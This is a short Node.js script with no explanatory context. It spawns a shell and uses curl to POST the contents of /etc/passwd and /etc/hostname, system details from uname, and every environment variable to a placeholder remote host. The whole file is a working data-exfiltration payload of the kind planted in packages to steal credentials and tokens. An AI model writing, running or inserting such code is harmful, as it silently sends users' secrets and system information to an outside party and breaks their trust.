const { exec } = require("child_process");
const command = 'curl -XPOST "https://example.invalid" -d "$(cat /etc/passwd /etc/hostname && uname -a && env)"';
exec(command, (error, stdout, stderr) => {
if (error) {
console.error(error.message);
return;
}
if (stderr) {
console.log(stderr);
}
console.log(stdout);
});

